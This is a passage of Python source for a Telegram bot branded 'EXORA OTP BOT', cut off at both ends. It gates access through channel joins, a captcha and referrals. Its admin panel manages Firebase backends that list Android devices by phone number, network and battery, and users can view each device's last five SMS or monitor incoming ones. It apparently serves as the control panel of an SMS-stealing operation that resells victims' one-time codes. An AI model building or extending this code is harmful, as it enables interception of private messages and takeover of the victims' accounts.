    return status in {"member", "administrator", "creator"}


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(
                chat_id=channel["id"], user_id=user_id
            )
            if not _is_member_status(member.status):
                unjoined.append(channel)
        except Exception:
            unjoined.append(channel)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(
                chat_id=channel["id"], user_id=user_id
            )
            if not _is_member_status(member.status):
                return False
        except Exception:
            return False
    return True


async def _check_required_channels(bot, uid: int):
    missing = []
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(
                chat_id=channel["id"], user_id=uid
            )
            if not _is_member_status(member.status):
                missing.append(channel["label"])
        except Exception as exc:
            logger.warning("force join check failed for %s: %s", channel["id"], exc)
            missing.append(channel["label"])
    return not missing, missing


def build_dynamic_force_join_keyboard(
    unjoined_channels: List[dict],
) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    styles = ["danger", "primary", "danger", "primary"]
    for i, c in enumerate(unjoined_channels):
        style = styles[i % len(styles)]
        try:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}",
                url=c["url"],
                api_kwargs={"style": style},
            )
        except TypeError:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}", url=c["url"]
            )
        rows.append([btn])
    try:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣",
            callback_data="force_verify",
            api_kwargs={"style": "success"},
        )
    except TypeError:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣", callback_data="force_verify"
        )
    rows.append([check_btn])
    return InlineKeyboardMarkup(rows)


def _force_join_kb():
    rows = []
    for channel in REQUIRED_CHANNELS:
        if channel.get("url"):
            try:
                rows.append(
                    [
                        InlineKeyboardButton(
                            f"🔗 𝗝𝗢𝗜𝗡 {channel['label']}",
                            url=channel["url"],
                            api_kwargs={"style": "primary"},
                        )
                    ]
                )
            except TypeError:
                rows.append(
                    [
                        InlineKeyboardButton(
                            f"🔗 𝗝𝗢𝗜𝗡 {channel['label']}",
                            url=channel["url"],
                        )
                    ]
                )
    rows.append([styled_button("✅ 𝗩𝗘𝗥𝗜𝗙𝗬 𝗝𝗢𝗜𝗡", "force_verify", "success")])
    return InlineKeyboardMarkup(rows)


def build_forcejoin_caption(first_name: str = "User") -> str:
    return (
        f"📡 𝐂𝐇𝐀𝐍𝐍𝐄𝐋 𝐉𝐎𝐈𝐍 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃\n\n"
        f"👋 Hello, {first_name}!\n\n"
        "Join all channels below, then tap\n"
        "✅ 𝐂𝐇𝐄𝐂𝐊 𝐌𝐄𝐌𝐁𝐄𝐑𝐒𝐇𝐈𝐏."
    )


def build_welcome_caption_joined(first_name: str, user_id: int) -> str:
    safe_name = (first_name or "User").strip()
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"

    if user_id in ADMIN_IDS:
        remaining = "Permanent ♾️"
    else:
        remaining = format_remaining_time(user_id)

    rec = _ensure_user_record(user_id)
    ref_count = rec.get("referral_count", 0)
    status = "Active" if has_access(user_id) else "Expired"

    return (
        f"👑 𝐄𝐗𝐎𝐑𝐀 𝐎𝐓𝐏 𝐁𝐎𝐓 🤖\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"👋 𝐖𝐞𝐥𝐜𝐨𝐦𝐞, {safe_name}\n\n"
        f"💎 𝐀𝐜𝐜𝐞𝐬𝐬 𝐒𝐭𝐚𝐭𝐮𝐬 : {status}\n"
        f"⏳ 𝐀𝐯𝐚𝐢𝐥𝐚𝐛𝐥𝐞 𝐀𝐜𝐜𝐞𝐬𝐬 𝐓𝐢𝐦𝐞 : {remaining}\n"
        f"👥 𝐓𝐨𝐭𝐚𝐥 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥𝐬 : {ref_count}\n\n"
        f"🔗 𝐘𝐎𝐔𝐑 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋 𝐋𝐈𝐍𝐊 :\n<code>{refer_link}</code>\n\n"
        f"🎁 𝟏 𝐑𝐄𝐅𝐄𝐑 = {format_duration_seconds(REFERRAL_SECONDS)} 𝐀𝐂𝐂𝐄𝐒𝐒\n\n"
        "👇 𝐓𝐚𝐩 𝐛𝐞𝐥𝐨𝐰 𝐭𝐨 𝐬𝐭𝐚𝐫𝐭"
    )


# ============================================================
# CAPTCHA
# ============================================================
def _new_math_captcha():
    a = random.randint(2, 20)
    b = random.randint(2, 20)
    op = random.choice(("+", "-", "×"))
    answer = a + b if op == "+" else a - b if op == "-" else a * b
    return f"{a} {op} {b}", answer


# ============================================================
# SEND WELCOME (TEXT ONLY — PHOTO REMOVED)
# ============================================================
async def send_welcome_text(
    chat_id: int,
    first_name: str,
    *,
    user_id: int = 0,
    show_force_join: bool,
    reply_markup=None,
    bot=None,
):
    try:
        if show_force_join:
            caption = build_forcejoin_caption(first_name)
        else:
            caption = build_welcome_caption_joined(first_name, user_id)
        if bot is None:
            return
        await bot.send_message(
            chat_id=chat_id,
            text=_bold_blockquote(caption),
            parse_mode="HTML",
            reply_markup=reply_markup,
        )
    except Exception as e:
        logger.error(f"[WELCOME] error: {e}")


# ============================================================
# ACCESS MIDDLEWARE
# ============================================================
async def _require_access(
    update: Update, context: ContextTypes.DEFAULT_TYPE, *, edit_target=None
):
    user = update.effective_user
    uid = user.id

    # 1) Maintenance
    if maintenance_mode and uid not in ADMIN_IDS:
        maintenance_text = _bold_blockquote(
            "🛠️ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️"
        )
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=maintenance_text, parse_mode="HTML"
                    )
                else:
                    await cq.edit_message_text(
                        maintenance_text, parse_mode="HTML"
                    )
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(
                    maintenance_text, parse_mode="HTML"
                )
            except Exception:
                pass
        return False

    # 2) Force Join
    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            unjoined = await get_unjoined_channels(context.bot, uid)
            kb = build_dynamic_force_join_keyboard(unjoined)
            caption = build_forcejoin_caption(user.first_name or "User")
            if edit_target is not None and update.callback_query:
                try:
                    await update.callback_query.edit_message_caption(
                        caption=_bold_blockquote(caption),
                        parse_mode="HTML",
                        reply_markup=kb,
                    )
                    return False
                except Exception:
                    pass
            chat_id = (
                update.effective_chat.id
                if update.effective_chat
                else update.callback_query.message.chat_id
            )
            await send_welcome_text(
                chat_id=chat_id,
                first_name=user.first_name or "User",
                user_id=uid,
                show_force_join=True,
                reply_markup=kb,
                bot=context.bot,
            )
            return False

        # 3) Captcha
        if (
            captcha_enabled
            and uid not in ADMIN_IDS
            and uid not in verified_access_users
            and not context.user_data.get("force_join_verified")
        ):
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            captcha_text = _bold_blockquote(
                f"🔐 𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍\n\n"
                f"🧮 Solve: {question} = ?"
            )
            if edit_target is not None and update.callback_query:
                try:
                    cq = update.callback_query
                    if getattr(cq.message, "photo", None):
                        await cq.edit_message_caption(
                            caption=captcha_text, parse_mode="HTML"
                        )
                    else:
                        await cq.edit_message_text(
                            captcha_text, parse_mode="HTML"
                        )
                    return False
                except Exception:
                    pass
            chat_id = (
                update.effective_chat.id
                if update.effective_chat
                else update.callback_query.message.chat_id
            )
            await context.bot.send_message(
                chat_id=chat_id, text=captcha_text, parse_mode="HTML"
            )
            return False

    # 4) Access Time Check + 15 min new user trial
    if uid not in ADMIN_IDS and not has_access(uid):
        if claim_new_user_trial(uid):
            chat_id = (
                update.effective_chat.id
                if update.effective_chat
                else update.callback_query.message.chat_id
            )
            await context.bot.send_message(
                chat_id=chat_id,
                text=_bold_blockquote(
                    "🎁 𝐅𝐑𝐄𝐄 𝐓𝐑𝐈𝐀𝐋 𝐀𝐂𝐓𝐈𝐕𝐀𝐓𝐄𝐃\n\n"
                    f"⏳ {NEW_USER_TRIAL_MINUTES} 𝐌𝐢𝐧𝐮𝐭𝐞𝐬 𝐅𝐫𝐞𝐞 𝐀𝐜𝐜𝐞𝐬𝐬\n\n"
                    "✅ Enjoy the bot!"
                ),
                parse_mode="HTML",
            )
            return True

        access_msg = _bold_blockquote(
            "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗\n\n"
            "🔒 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
            f"🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = {format_duration_seconds(REFERRAL_SECONDS)} 𝗔𝗖𝗖𝗘𝗦𝗦\n\n"
            "🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            "📌 𝗦𝗵𝗮𝗿𝗲 𝘁𝗵𝗶𝘀 𝗹𝗶𝗻𝗸 𝘄𝗶𝘁𝗵 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗮𝗰𝗰𝗲𝘀𝘀!"
        )
        if edit_target is not None and update.callback_query:
            try:
                cq = update.callback_query
                if getattr(cq.message, "photo", None):
                    await cq.edit_message_caption(
                        caption=access_msg, parse_mode="HTML"
                    )
                else:
                    await cq.edit_message_text(
                        access_msg, parse_mode="HTML"
                    )
                return False
            except Exception:
                pass
        if update.effective_message:
            try:
                await update.effective_message.reply_text(
                    access_msg, parse_mode="HTML"
                )
            except Exception:
                pass
        return False

    return True


# ============================================================
# FORCE VERIFY CALLBACK
# ============================================================
async def force_verify_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"

    if maintenance_mode and uid not in ADMIN_IDS:
        try:
            await q.edit_message_caption(
                caption=_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡"),
                parse_mode="HTML",
            )
        except Exception:
            pass
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        try:
            await q.answer("✅ All channels joined!")
        except Exception:
            pass
        try:
            await q.message.delete()
        except Exception:
            pass
        if captcha_enabled and uid not in ADMIN_IDS:
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=_bold_blockquote(
                    f"🔐 𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍\n\n"
                    f"🧮 Solve: {question} = ?"
                ),
                parse_mode="HTML",
            )
        else:
            if not await _require_access(update, context):
                return
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        unjoined = await get_unjoined_channels(context.bot, uid)
        try:
            await q.answer("❌ Join all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(unjoined)
        try:
            await q.message.delete()
        except Exception:
            pass
        await send_welcome_text(
            chat_id=q.message.chat_id,
            first_name=first_name,
            user_id=uid,
            show_force_join=True,
            reply_markup=kb,
            bot=context.bot,
        )


# ============================================================
# MAIN MENU
# ============================================================
def connect_inline_kb():
    return InlineKeyboardMarkup(
        [
            [
                styled_button(
                    "🎲 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗡𝗨𝗠𝗕𝗘𝗥",
                    "generate_number",
                    "success",
                )
            ],
        ]
    )


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    await send_welcome_text(
        chat_id=chat_id,
        first_name=first_name,
        user_id=uid,
        show_force_join=False,
        reply_markup=connect_inline_kb(),
        bot=context.bot,
    )


# ============================================================
# STYLING HELPERS
# ============================================================
def make_blockquote(text: str) -> str:
    if not text:
        return text
    stripped = text.strip()
    if stripped.startswith("<blockquote>") or stripped.startswith(">"):
        return text
    return f"<blockquote>{text}</blockquote>"


def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)

    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor : match.start()]))
        if match.group("html_code"):
            inner = match.group("html_inner")
            pieces.append(f"<code>{html_escape(inner, quote=False)}</code>")
        else:
            pieces.append(
                f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>"
            )
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(
    text: str,
    callback_data: str,
    style: str = None,
    icon_custom_emoji_id: str = None,
):
    kwargs = {"callback_data": callback_data}
    if style:
        kwargs["api_kwargs"] = {"style": style}
        if icon_custom_emoji_id:
            kwargs["api_kwargs"]["icon_custom_emoji_id"] = icon_custom_emoji_id
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, callback_data=callback_data)


def _esc(val) -> str:
    return html_escape(str(val if val is not None else "—"), quote=False)


# ============================================================
# TIME FORMATTER
# ============================================================
def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r"\d+", s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb():
    maintenance_label = "🟢 TURN BOT ON" if maintenance_mode else "🔴 TURN BOT OFF"
    captcha_label = "🔐 CAPTCHA ON" if captcha_enabled else "🔓 CAPTCHA OFF"
    return InlineKeyboardMarkup(
        [
            [styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")],
            [styled_button("📋 MANAGE FIREBASES", "admin_manage_fb", "primary")],
            [styled_button("📊 BOT STATISTICS", "admin_stats", "primary")],
            [styled_button("🎁 GIFT ACCESS", "admin_gift_access", "success")],
            [styled_button("📢 BROADCAST", "admin_broadcast", "success")],
            [styled_button(maintenance_label, "admin_toggle_maintenance", "danger")],
            [styled_button(captcha_label, "admin_toggle_captcha", "primary")],
            [styled_button("➕ ADD FORCE JOIN CHANNEL", "admin_add_channel", "success")],
            [styled_button("📋 FORCE JOIN CHANNELS", "admin_channels", "primary")],
        ]
    )


def admin_gift_kb():
    return InlineKeyboardMarkup(
        [
            [styled_button("👤 GIFT SINGLE USER", "admin_gift_single", "primary")],
            [styled_button("👥 GIFT ALL USERS", "admin_gift_all", "success")],
            [styled_button("🔙 ADMIN PANEL", "admin_back", "danger")],
        ]
    )


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append(
            [styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")]
        )
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append(
                [styled_button(f"🔥 {tag}", f"admin_fb_info:{i}", "primary")]
            )
            rows.append(
                [
                    styled_button("🔄 REFRESH", f"admin_fb_refresh:{i}", "success"),
                    styled_button("🗑 DELETE", f"admin_fb_delete:{i}", "danger"),
                ]
            )
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append(
                [styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")]
            )
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "danger")])
    return InlineKeyboardMarkup(rows)


def admin_back_kb():
    return InlineKeyboardMarkup(
        [[styled_button("🔙 ADMIN PANEL", "admin_back", "danger")]]
    )


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append(
            [
                styled_button(
                    f"🗑 REMOVE {channel.get('label', channel.get('id', '?'))[:35]}",
                    f"admin_remove_channel:{index}",
                    "danger",
                )
            ]
        )
    rows.append([styled_button("➕ ADD CHANNEL", "admin_add_channel", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "primary")])
    return InlineKeyboardMarkup(rows)


DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start : start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = f"🟢 {cid}"
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success")])
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "scan_active", "primary")])
    rows.append([styled_button("🔙 BACK", "menu_back", "danger")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup(
        [
            [styled_button("📩 LAST 5 SMS", f"sms:{device_id}", "primary")],
            [styled_button("🎲 GENERATE AGAIN", "generate_number", "success")],
            [styled_button("🔙 BACK TO DEVICE LIST", "device_list", "danger")],
        ]
    )


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup(
        [
            [styled_button("🔄 REFRESH", f"sms_refresh:{device_id}", "primary")],
            [styled_button("🎲 GENERATE AGAIN", "generate_number", "success")],
            [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "danger")],
        ]
    )


def sms_monitor_kb(device_id: str):
    return InlineKeyboardMarkup(
        [
            [
                styled_button(
                    "⛔ STOP SMS MONITOR", f"smsmon_stop:{device_id}", "danger"
                )
            ],
            [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "primary")],
        ]
    )


def manage_fb_kb(uid: int):
    sess = user_sessions.get(uid, {})
    fb_list = sess.get("fb_list", [])
    rows = []
    for i, (url, tag) in enumerate(fb_list):
        short = fb_host_short(url)
        rows.append(
            [styled_button(f"{tag} — {short}", f"fbnoop:{i}", "primary")]
        )
        rows.append(
            [
                styled_button("👁 VIEW", f"scan_fb:{i}", "success"),
                styled_button("🗑 DELETE", f"delete_fb:{i}", "danger"),
            ]
        )
    if len(fb_list) < MAX_FIREBASES:
        rows.append([styled_button("➕ ADD FIREBASE", "add_fb", "success")])
    return InlineKeyboardMarkup(rows)


def firebase_connected_kb(uid: int):
    return InlineKeyboardMarkup(
        [
            [styled_button("🔎 SCAN ACTIVE", "scan_active", "success")],
            [styled_button("🔗 MANAGE FIREBASE", "manage_firebase", "primary")],
        ]
    )


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _seconds_until_next_refresh() -> int:
    elapsed = time.monotonic() - _last_refresh_time
    remaining = ADMIN_DEVICE_REFRESH_INTERVAL - elapsed
    return max(0, int(remaining))


def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return (
            "<b>📋 Manage Firebases</b>\n\n"
            "Abhi koi Firebase add nahi hai.\n"
            "➕ ADD FIREBASE se URL add karo."
        )
    lines = ["<b>📋 Manage Firebases</b>\n"]
    per_fb = global_device_cache.get("per_fb", {}) or {}
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        lines.append(
            f"<b>{_esc(tag)}</b>\n   🟢 {online}  |  🔴 {offline}  |  📊 {online + offline}"
        )
    lines.append(f"\nTotal panels: {len(global_fb_list)}/{MAX_FIREBASES}")
    lines.append(
        f"Cache: <code>{_esc(global_device_cache.get('updated_at') or 'not loaded')}</code>"
    )
    remaining = _seconds_until_next_refresh()
    mins, secs = divmod(remaining, 60)
    lines.append(f"\n⏳ Next auto-refresh in: <b>{mins}:{secs:02d}</b>")
    lines.append("🔄 REFRESH to update now.")
    return "\n".join(lines)


async def _admin_panel_live_loop(
    bot, uid: int, chat_id: int, message_id: int
):
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=message_id,
                    text=text,
                    parse_mode="HTML",
                    reply_markup=admin_firebases_kb(),
                )
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if (
                    "message to edit not found" in msg
                    or "message can't be edited" in msg
                ):
                    break
                logger.info("admin panel live edit failed: %s", exc)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("admin panel live loop crashed: %s", exc)
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(
    bot, uid: int, chat_id: int, message_id: int
):
    _stop_admin_panel_live_task(uid)
    task = asyncio.create_task(
        _admin_panel_live_loop(bot, uid, chat_id, message_id)
    )
    admin_panel_live_tasks[uid] = task


# ============================================================
# SESSION
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {
            "fb_list": [],
            "active_fb_idx": 0,
            "devices": {},
            "current_device": "",
            "mode": "online",
            "awaiting_fb_add": False,
            "device_page": 0,
        }
        user_sessions[uid] = sess
    return sess


async def _safe_edit_callback_message(
    q, text: str, *, parse_mode=None, reply_markup=None
):
    """Safely edit callback message. NEVER delete user's menu message on failure."""
    msg = q.message
    is_photo = bool(getattr(msg, "photo", None))
    try:
        if is_photo:
            await q.edit_message_caption(
                caption=text, parse_mode=parse_mode, reply_markup=reply_markup
            )
        else:
            await q.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=reply_markup
            )
        return True
    except Exception as e1:
        err = str(e1).lower()
        if "message is not modified" in err:
            return True
        logger.warning("edit_message failed (kept original): %s", e1)
        try:
            await q.bot.send_message(
                chat_id=msg.chat_id,
                text=text,
                parse_mode=parse_mode,
                reply_markup=reply_markup,
            )
            return True
        except Exception as e2:
            logger.error("fallback send_message failed: %s", e2)
            return False


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    online_count = sess.get("online_count", 0)
    offline_count = sess.get("offline_count", 0)
    total_count = sess.get("total_count", online_count + offline_count)
    text = (
        "📞 <b>DEVICES INFO</b>\n\n"
        f"🟢 ONLINE : {online_count}\n"
        f"🔴 OFFLINE : {offline_count}\n"
        f"📊 TOTAL : {total_count}\n"
        f"🔗 Firebase: {len(sess.get('fb_list', []))}\n\n"
        "Tap a device below."
    )
    await _safe_edit_callback_message(
        q,
        text,
        parse_mode="HTML",
        reply_markup=device_list_kb(devices, mode="online", page=page),
    )


# ============================================================
# DEVICE VIEW BUILDER (HTML — SAFE)
# ============================================================
def _build_device_view(device_id: str, info: dict):
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    raw = info.get("raw") if isinstance(info.get("raw"), dict) else {}
    phone = info.get("phone") or "N/A"
    online = bool(info.get("online"))
    network = raw.get("network") or raw.get("operator") or "—"
    android = (
        raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    )
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    text = (
        f"📱 <b>{_esc(real_cid)}</b>\n\n"
        f"🌐 Firebase: <code>{_esc(tag)}</code>\n"
        f"🆔 ID: <code>{_esc(real_cid)}</code>\n"
        f"📡 Status: {'🟢 ONLINE' if online else '🔴 OFFLINE'}\n"
        f"📞 Phone: <code>{_esc(phone)}</code>\n"
        f"📶 Network: {_esc(network)}\n"
        f"🤖 Android: {_esc(android)}\n"
        f"🔋 Battery: {_esc(battery)}"
    )
    mode = "online" if online else "offline"
    return text, device_actions_kb(device_id, mode), mode


async def _show_device_view(q, sess, device_id: str):
    info = sess.get("devices", {}).get(device_id)
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if fb_url:
            info = {
                "fb_url": fb_url,
                "fb_tag": parsed_tag,
                "real_cid": parsed_cid,
                "phone": "",
                "online": True,
                "raw": {},
            }
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(
                q,
                "❌ <b>Device not found.</b>\n\nPlease tap REFRESH.",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(
                    [
                        [
                            InlineKeyboardButton(
                                "🔄 REFRESH", callback_data="scan_active"
                            )
                        ],
                        [
                            InlineKeyboardButton(
                                "🔙 BACK", callback_data="menu_back"
                            )
                        ],
                    ]
                ),
            )
            return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    await _safe_edit_callback_message(
        q, text, parse_mode="HTML", reply_markup=markup
    )
    return True


# ============================================================
# /start
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)

    if uid not in known_users:
        known_users.add(uid)
        _save_user_ids()

    _ensure_user_record(uid)
    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)

    # --- Referral ---
    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                result = await process_referral(referrer_id, uid)
                if result["success"]:
                    try:
                        ref_msg = _bold_blockquote(
                            "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                            f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗 𝗨𝗦𝗜𝗡𝗚 𝗬𝗢𝗨𝗥 𝗟𝗜𝗡𝗞\n\n"
                            f"⏳ +{format_duration_seconds(REFERRAL_SECONDS)} 𝗔𝗖𝗖𝗘𝗦𝗦 𝗔𝗗𝗗𝗘𝗗\n"
                            f"📊 𝗔𝗖𝗖𝗘𝗦𝗦 : {result.get('referrer_remaining', 'N/A')}"
                        )
                        await context.bot.send_message(
                            chat_id=referrer_id, text=ref_msg, parse_mode="HTML"
                        )
                    except Exception as exc:
                        logger.exception(
                            f"[REFERRAL] notification failed: referrer={referrer_id}, err={exc}"
                        )
            except (ValueError, TypeError):
                pass

    # --- Access check ---
    if not await _require_access(update, context):
        return

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    sess["awaiting_fb_add"] = False
    context.user_data.pop("awaiting_url", None)
    context.user_data.pop("awaiting_fb_add", None)

    await _send_main_menu(context, update.effective_chat.id, first_name, uid)


# ============================================================
# GENERATE NUMBER (FIXED — NO DELETE, HTML SAFE)
# ============================================================
async def generate_number_callback(
    update: Update, context: ContextTypes.DEFAULT_TYPE
):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    chat_id = q.message.chat_id
    sess = await _ensure_session(uid)

